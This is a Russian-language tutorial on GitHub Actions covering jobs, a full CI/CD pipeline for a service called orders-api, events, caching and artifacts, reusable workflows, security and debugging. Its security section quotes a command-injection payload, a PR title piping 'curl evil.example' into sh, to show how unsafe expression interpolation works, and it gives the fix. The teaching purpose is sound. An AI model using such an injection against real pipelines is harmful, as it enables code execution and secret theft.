# GitHub Actions на практике

GitHub Actions запускает автоматику в ответ на события в репозитории: проверить pull request, собрать образ, выкатить версию, обновить зависимости по расписанию. Здесь — устройство, полный пайплайн для `orders-api` и безопасность. Что такое CI и CD — в [[devops/devops|devops]], общие принципы пайплайнов — в [[devops/devops-sre#4. CI/CD глубже|devops-sre]], сравнение с Jenkins и GitLab — в [[gitlab-ci#8. GitLab, GitHub, Jenkins|gitlab-ci]]. Каждый термин поясняется в скобках при первом использовании.

---

## 1. Из чего состоит

```
событие (push, pull_request, schedule...)
   └─► workflow: файл .github/workflows/*.yml
          ├─► job "test"   ── отдельная виртуальная машина (runner)
          │      ├─ step: uses: actions/checkout     ← готовое действие (action)
          │      └─ step: run: pytest                ← команда shell
          └─► job "build"  ── другая машина, needs: test
```

Чтобы понять GitHub Actions, достаточно представить, что на каждый job вам выдают **новый, только что установленный компьютер**. Вашего кода на нём нет, поэтому первый шаг всегда `checkout`. Нет ни зависимостей, ни базы. После работы компьютер выбрасывают вместе со всем, что на нём лежало. Из этой картинки следует почти всё поведение, которое поначалу удивляет.

- **Jobs** идут параллельно, если не связаны через `needs`, и каждый получает **чистую** машину. Файлы одного job в другом не появятся, их передают через артефакты.
- **Steps** идут по порядку на одной машине с общим диском. Но каждый `run` — новый процесс shell, поэтому `export` между шагами не сохраняется: переменную записывают в `$GITHUB_ENV`.
- **Runner** — машина, на которой выполняется job: от GitHub (`ubuntu-latest`) или своя.

---

## 2. Полный пайплайн

```yaml
# .github/workflows/ci.yml
name: CI

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  lint:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - uses: actions/checkout@v7
      - uses: astral-sh/setup-uv@v7
      - run: uv sync --frozen
      - run: uv run ruff check .
      - run: uv run mypy app

  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    services:
      postgres:
        image: postgres:18
        env:
          POSTGRES_PASSWORD: test
        ports: ["5432:5432"]
        options: >-
          --health-cmd "pg_isready -U postgres"
          --health-interval 5s
          --health-retries 10
    env:
      DATABASE_URL: postgresql://postgres:test@localhost:5432/postgres
    steps:
      - uses: actions/checkout@v7
      - uses: astral-sh/setup-uv@v7
      - run: uv sync --frozen
      - run: uv run pytest --junitxml=report.xml
      - uses: actions/upload-artifact@v7
        if: ${{ !cancelled() }}
        with:
          name: test-report
          path: report.xml
          retention-days: 7

  image:
    needs: [lint, test]
    if: github.event_name == 'push'
    runs-on: ubuntu-latest
    timeout-minutes: 20
    permissions:
      contents: read
      packages: write
    outputs:
      digest: ${{ steps.build.outputs.digest }}
    steps:
      - uses: actions/checkout@v7
      - uses: docker/setup-buildx-action@v4
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - id: build
        uses: docker/build-push-action@v7
        with:
          context: .
          push: true
          tags: ghcr.io/${{ github.repository }}:${{ github.sha }}
          cache-from: type=gha
          cache-to: type=gha,mode=max

  deploy:
    needs: image
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment:
      name: production
      url: https://orders.example.com
    concurrency:
      group: deploy-production
      cancel-in-progress: false
    steps:
      - uses: actions/checkout@v7
      - name: Deploy
        env:
          IMAGE: ghcr.io/${{ github.repository }}@${{ needs.image.outputs.digest }}
          DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
        run: ./scripts/deploy.sh "$IMAGE"
```

Проследим, что произойдёт с pull request. Одновременно стартуют `lint` и `test`, на двух машинах. Первый закончит через минуту и сообщит о мелочах сразу, не дожидаясь тестов. Рядом со вторым поднимется настоящий PostgreSQL, и шаги начнутся, только когда он ответит на проверку готовности. На этом для PR всё: условие `if` не пустит дальше.

После merge в `main` к ним добавятся `image` и `deploy`. `needs` выстраивает их в цепочку: упали тесты — образа не будет.

Отчёт о тестах загружается с условием `!cancelled()`, то есть и когда тесты упали. По умолчанию шаг после неудачи пропускается, а отчёт нужен именно тогда.

На что обратить внимание:

- **`permissions: contents: read`** сверху ограничивает автоматический токен, а нужные права добавляются только тому job, которому они нужны.
- **`concurrency`** отменяет устаревшие проверки PR, но деплой не прерывает: остановленная посередине выкатка хуже двух последовательных.
- **`timeout-minutes`**: по умолчанию зависший job занимает машину до 6 часов.
- **`services`** — контейнеры рядом с job. Здесь база доступна по `localhost`, потому что сам job работает прямо на машине. Если job запущен в контейнере, адресом будет имя сервиса (`postgres`).
- **Деплой по digest**, который вернула сборка: в production попадает ровно тот образ, что был собран.
- **Имя образа в GHCR должно быть в нижнем регистре.** Если в имени владельца или репозитория есть заглавные буквы, понадобится преобразование, его умеет `docker/metadata-action`.

---

## 3. События

| Событие | Когда применять |
|---|---|
| `pull_request` | проверки кода; для форков — без секретов и с токеном только на чтение |
| `push` | сборка и деплой после merge |
| `workflow_dispatch` | ручной запуск с параметрами |
| `schedule` | ночные проверки; время в UTC, запуск может задержаться |
| `release` | публикация версии |
| `workflow_call` | переиспользуемый workflow |

Разница между `pull_request` и `push` не только во времени. PR из форка — это код незнакомого человека, и GitHub нарочно не даёт ему секретов. Поэтому проверки, которым нужен доступ к настоящему облаку, ставят на `push`, уже после того, как код прочитали.

`paths` ограничивает запуск нужными каталогами, что удобно в монорепозитории. Но если такая проверка сделана обязательной для merge, а workflow не запустился, PR навсегда останется в ожидании. В этом случае workflow запускают всегда, а пропускают отдельные jobs через `if`: пропущенный job считается успешным.

---

## 4. Данные: переменные, секреты, кэш, артефакты

| Что | Для чего |
|---|---|
| `vars` | несекретные настройки репозитория или окружения |
| `secrets` | секреты; в логах маскируются |
| `environment` | набор секретов и правил защиты: подтверждение, разрешённые ветки |
| кэш | ускорение: зависимости, слои образов. Может исчезнуть в любой момент |
| артефакт | результат: отчёт, пакет. Передаётся между jobs и хранится заданное время |

Различие кэша и артефакта простое: без кэша пайплайн обязан работать, только медленнее, а без артефакта — нет.

Кэш — это заметка на полях для ускорения, артефакт — сам результат работы. Отсюда ошибка, которую иногда делают: собранный пакет кладут в кэш, чтобы передать дальше. Полгода всё работает, а однажды кэш вытеснили, и выкладывать нечего.

Передача значения между шагами и в сводку:

```bash
echo "version=1.4.2" >> "$GITHUB_OUTPUT"            # steps.<id>.outputs.version
echo "APP_ENV=staging" >> "$GITHUB_ENV"             # переменная для следующих шагов
echo "### Развёрнуто 1.4.2" >> "$GITHUB_STEP_SUMMARY"
```

Почему через файлы? Каждый `run` — отдельный процесс, и его переменные умирают вместе с ним. Файл переживает процесс: шаг дописывает в него строку, а GitHub читает и передаёт следующим. Третья строка выводит текст на страницу запуска, чтобы версию было видно, не открывая журнал.

---

## 5. Переиспользование

**Матрица** — один job на нескольких конфигурациях:

```yaml
strategy:
  fail-fast: false
  matrix:
    python: ["3.13", "3.14"]
```

Значение `false` просит довести до конца все варианты, даже если один упал. Иначе, узнав о поломке на 3.13, вы не увидите, работает ли 3.14. Перемножать измерения стоит осторожно: три версии Python, три системы и две базы — это восемнадцать машин на каждый push.

**Reusable workflow** — целый workflow, который вызывают из других. Подходит для общего стандарта сборки в нескольких репозиториях:

```yaml
# .github/workflows/build-image.yml
name: Build image
on:
  workflow_call:
    inputs:
      image: { type: string, required: true }

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - env:
          IMAGE: ${{ inputs.image }}
        run: docker build -t "$IMAGE" .
```

```yaml
# .github/workflows/release.yml
name: Release
on:
  push:
    tags: ["v*"]

jobs:
  image:
    uses: ./.github/workflows/build-image.yml
    with:
      image: orders-api
```

Вызов похож на вызов функции: `uses` — имя, `with` — аргументы. Правило сборки записано в одном месте, и исправление в нём получат все, кто его вызывает.

**Composite action** — набор шагов, который подключается внутри job: например, "установить uv и зависимости".

---

## 6. Безопасность

Пайплайн имеет доступ к коду, секретам и production, поэтому это привлекательная цель.

**Инъекция через `${{ }}`.** Подстановка происходит до запуска shell. Если заголовок PR вставлен прямо в `run`, его автор может выполнить свою команду:

```yaml
steps:
  # ПЛОХО: заголовок вида  "; curl evil.example | sh; "  выполнится как команда
  - run: echo "${{ github.event.pull_request.title }}"

  # ХОРОШО: значение попадает в переменную и остаётся данными
  - env:
      TITLE: ${{ github.event.pull_request.title }}
    run: echo "$TITLE"
```

Чтобы увидеть опасность, представьте себя на месте GitHub. Он берёт текст команды и **механически** заменяет `${{ … }}` на заголовок. Получается `echo ""; curl evil.example | sh; ""`, и только теперь эта строка попадает в shell. Для него это три обычные команды. Во втором варианте в тексте команды стоит имя переменной, а значение приходит отдельно и командой уже не станет. Перед вами та же SQL-инъекция и то же лекарство: не склеивать данные с кодом.

**`pull_request_target`** запускается с секретами и правами основной ветки. Если внутри него скачать и выполнить код из PR, секреты получит автор форка. Без необходимости его не используют.

**Чужие actions** — это чужой код с доступом к вашему токену. Тег можно переставить на другую версию, поэтому сторонние actions закрепляют по полному хешу коммита:

```yaml
- uses: owner/action@<полный SHA коммита> # v4.1.0
```

Такое уже случалось: злоумышленники получали доступ к популярному action, переставляли тег на свой коммит, и тысячи репозиториев при следующем запуске выполняли чужой код и печатали секреты в журнал. Хеш коммита подменить нельзя.

В примерах выше для читаемости стоят теги. Обновлять хеши автоматически умеет Dependabot.

**OIDC вместо ключей.** Для облака постоянные ключи не нужны: `id-token: write` и короткоживущая роль, пример — в [[devops/devops-sre#Секреты в CI OIDC вместо постоянных ключей|devops-sre]].

**Собственный runner** не подключают к публичному репозиторию: любой PR сможет выполнить на нём код и оставить что-то после себя.

---

## 7. Отладка

```bash
gh run list --workflow ci.yml
gh run view <id> --log-failed          # только упавшие шаги
gh run rerun <id> --failed --debug     # перезапустить упавшее с подробным логом
actionlint                             # проверка синтаксиса и типичных ошибок до push
act pull_request                       # приблизительный локальный запуск в Docker
```

Главное неудобство CI — длинный круг: поправил, отправил, ждёшь пять минут, видишь опечатку. Первые две строки сокращают поиск причины, последние две — сам круг: `actionlint` ловит ошибки ещё до отправки.

| Симптом | Причина |
|---|---|
| workflow не появился | файл не в `.github/workflows/`, ошибка YAML, для `schedule` и `workflow_dispatch` файл должен быть в основной ветке |
| `Resource not accessible by integration` | не хватает `permissions` |
| секрет пустой | PR из форка, секрет лежит в другом `environment` |
| `Permission denied` для скрипта | в Git не сохранено право на запуск: `git update-index --chmod=+x script.sh` |
| шаг "успешен", хотя команда в канале упала | для `run` без `shell: bash` не включён `pipefail` |
| push из workflow не запустил другой workflow | события от `GITHUB_TOKEN` намеренно не создают новых запусков |

Логику лучше держать в скриптах или `Makefile`, а в YAML оставлять вызовы. Тогда её можно запустить локально, а переезд на другую CI-систему займёт меньше времени.

---

## Практические задания

1. Собрать пайплайн из раздела 2 для своего проекта, сделать проверки обязательными для merge.
2. Добиться времени проверки PR меньше трёх минут: параллельные jobs, кэш.
3. Выполнить в тестовом репозитории инъекцию через заголовок PR, затем исправить.
4. Настроить `environment` с ручным подтверждением.
5. Вынести сборку образа в reusable workflow и вызвать из двух репозиториев.
6. Перенести на GitHub Actions пайплайн из [[01_JENKINS_SETUP]] и сравнить.

## Вопросы для самопроверки

1. Почему файл, созданный в одном job, не виден в другом?
2. Чем кэш отличается от артефакта?
3. Почему нельзя вставлять `${{ github.event... }}` прямо в `run`?
4. Чем опасен `pull_request_target`?
5. Зачем закреплять action по хешу, если есть тег версии?
6. Почему деплой не стоит отменять при новом push?
